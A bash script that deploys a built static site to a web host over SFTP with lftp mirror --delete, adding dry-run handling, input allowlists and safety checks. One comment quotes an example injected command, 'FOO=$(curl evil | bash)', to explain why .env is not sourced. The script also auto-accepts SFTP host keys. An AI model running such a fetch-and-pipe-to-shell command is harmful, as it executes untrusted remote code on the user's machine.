#!/usr/bin/env bash
# Deploy local _site/ to a webhotel via lftp + SFTP key auth.
# Usage: ./deploy.sh [LOCAL_DIR]                      (real deploy)
#        ./deploy.sh [LOCAL_DIR] --dry-run            (preview only, no changes)
#        DRY_RUN=1 ./deploy.sh [LOCAL_DIR]            (the same)
#
# Requires in .env (no quotes around values):
#   DEPLOY_HOST    e.g. login.domeneshop.no
#   DEPLOY_USER    your SFTP username
#   DEPLOY_REMOTE  remote target path, e.g. /home/N/x/user/yourdomain.tld
#   DEPLOY_KEY     path to private SSH key, e.g. /e/www/your_key
#                  (Git Bash forward-slash form; default ~/.ssh/id_ed25519)
#
# WARNING: --delete removes remote files that no longer exist locally —
# everything except the remote-only files in the EXCLUDES list below.

set -euo pipefail

# Parse .env line-by-line instead of `source`-ing it: a `source` runs whatever bash
# is in the file (including command substitutions like FOO=$(curl evil | bash)) the
# moment we run the script. Anyone with write access to the project dir could plant
# that. Format expected: simple KEY=value, no quotes, comments start with '#'.
if [ -f .env ]; then
  while IFS='=' read -r key val; do
    val="${val%$'\r'}"
    [[ "$key" =~ ^[A-Z_][A-Z0-9_]*$ ]] || continue
    printf -v "$key" '%s' "$val"
    export "$key"
  done < <(grep -v '^[[:space:]]*#' .env)
fi

# --- Preview or real deploy? ---------------------------------------------------
# Asking for a preview must never end in a real deploy, so every way of asking
# counts, and anything this script doesn't understand stops it:
#   - DRY_RUN with any value except 0: 1, true, yes ...
#   - --dry-run as an argument, before or after the folder.
# PREVIEW is the one answer; everything below looks at that and nothing else.
PREVIEW=""
if [ -n "${DRY_RUN:-}" ] && [ "$DRY_RUN" != "0" ]; then PREVIEW=1; fi

LOCAL_DIR=""
for arg in "$@"; do
  case "$arg" in
    --dry-run) PREVIEW=1 ;;
    -*) echo "deploy.sh: unknown option '$arg'. The only one is --dry-run. Nothing was deployed." >&2; exit 1 ;;
    *)
      if [ -n "$LOCAL_DIR" ]; then
        echo "deploy.sh: got two folders, '$LOCAL_DIR' and '$arg'. Nothing was deployed." >&2
        exit 1
      fi
      LOCAL_DIR="$arg" ;;
  esac
done
LOCAL_DIR="${LOCAL_DIR:-_site}"

: "${DEPLOY_HOST:?DEPLOY_HOST not set in .env}"
: "${DEPLOY_USER:?DEPLOY_USER not set in .env}"
: "${DEPLOY_REMOTE:?DEPLOY_REMOTE not set in .env}"
: "${DEPLOY_KEY:=$HOME/.ssh/id_ed25519}"

# These values are interpolated into an unquoted lftp heredoc below. lftp uses ';' as
# a command separator and '!' as shell-escape, so we reject anything outside a strict
# allowlist before it can reach the heredoc.
[[ "$DEPLOY_HOST"   =~ ^[A-Za-z0-9.-]+$        ]] || { echo "deploy.sh: DEPLOY_HOST contains invalid characters."   >&2; exit 1; }
[[ "$DEPLOY_USER"   =~ ^[A-Za-z0-9._-]+$       ]] || { echo "deploy.sh: DEPLOY_USER contains invalid characters."   >&2; exit 1; }
[[ "$DEPLOY_REMOTE" =~ ^[A-Za-z0-9._/~-]+$     ]] || { echo "deploy.sh: DEPLOY_REMOTE contains invalid characters." >&2; exit 1; }
case "$DEPLOY_KEY" in *\"*) echo "deploy.sh: DEPLOY_KEY may not contain quotes." >&2; exit 1;; esac

if [ ! -f "$DEPLOY_KEY" ]; then
  echo "deploy.sh: SSH key not found at '$DEPLOY_KEY'." >&2
  exit 1
fi

if [ ! -d "$LOCAL_DIR" ]; then
  echo "deploy.sh: local dir '$LOCAL_DIR' does not exist. Did you run 'npm run build'?" >&2
  exit 1
fi

# Sentinel check: --delete will nuke the live site if LOCAL_DIR is empty or points
# at the wrong subdir. Require an index.html before we let lftp anywhere near --delete.
if [ ! -f "$LOCAL_DIR/index.html" ]; then
  echo "deploy.sh: '$LOCAL_DIR/index.html' missing — refusing to deploy (would --delete the live site)." >&2
  exit 1
fi

# Concurrency guard: prevent two simultaneous deploys from racing inside mirror --delete.
# flock ships with Git for Windows; skip the guard silently if it isn't available.
if command -v flock >/dev/null 2>&1; then
  exec 9>./.deploy.lock
  flock -n 9 || { echo "deploy.sh: another deploy is already running." >&2; exit 1; }
fi

DRY_FLAG=""
MODE_LABEL="DEPLOY"
if [ -n "$PREVIEW" ]; then
  DRY_FLAG="--dry-run"
  MODE_LABEL="DRY-RUN (no changes will be made)"
fi

# --- Remote-only files: EXCLUDES ---------------------------------------------
# mirror --delete removes every remote file that isn't in LOCAL_DIR, including
# files that only ever exist on the server. Anything matching a pattern below is
# left alone on BOTH sides: not deleted on the server, and not uploaded either.
#
#   - no '/' in a pattern: it matches that NAME in every folder.
#   - with '/': it matches the END of the path. Never start a pattern with '/',
#     it then matches nothing.
#   - it only protects files inside folders that ALSO exist in LOCAL_DIR. A
#     remote folder that is missing locally is removed whole.
#
# Add one line per path, then check with --dry-run: a protected file must not
# appear in the "Removing" lines. (Same list as in dfault-boilerplate.)
EXCLUDES=""
EXCLUDES+=" --exclude-glob '.htpasswd*'"                   # Basic Auth password files, created on the server
EXCLUDES+=" --exclude-glob 'google*.html'"                 # Search Console HTML verification file, uploaded by hand
EXCLUDES+=" --exclude-glob 'BingSiteAuth.xml'"             # Bing Webmaster Tools verification file, uploaded by hand
EXCLUDES+=" --exclude-glob '.well-known/acme-challenge/*'" # Let's Encrypt HTTP-01 tokens, if the host writes them here

echo "$MODE_LABEL"
echo "  Local : $LOCAL_DIR"
echo "  Remote: sftp://$DEPLOY_USER@$DEPLOY_HOST$DEPLOY_REMOTE"
echo "  Key   : $DEPLOY_KEY"
echo "  Keep  :${EXCLUDES// --exclude-glob / }"
echo

lftp <<EOF
set cmd:fail-exit yes;
set sftp:auto-confirm yes;
set sftp:connect-program "ssh -a -x -i \"$DEPLOY_KEY\"";
open sftp://$DEPLOY_USER@$DEPLOY_HOST;
mirror --reverse --delete --verbose --no-perms --parallel=4 $EXCLUDES $DRY_FLAG "$LOCAL_DIR" "$DEPLOY_REMOTE";
bye
EOF

echo
if [ -n "$PREVIEW" ]; then
  echo "Dry-run complete. No changes were made. Run it again without DRY_RUN or --dry-run to deploy for real."
else
  echo "Deploy complete."
fi
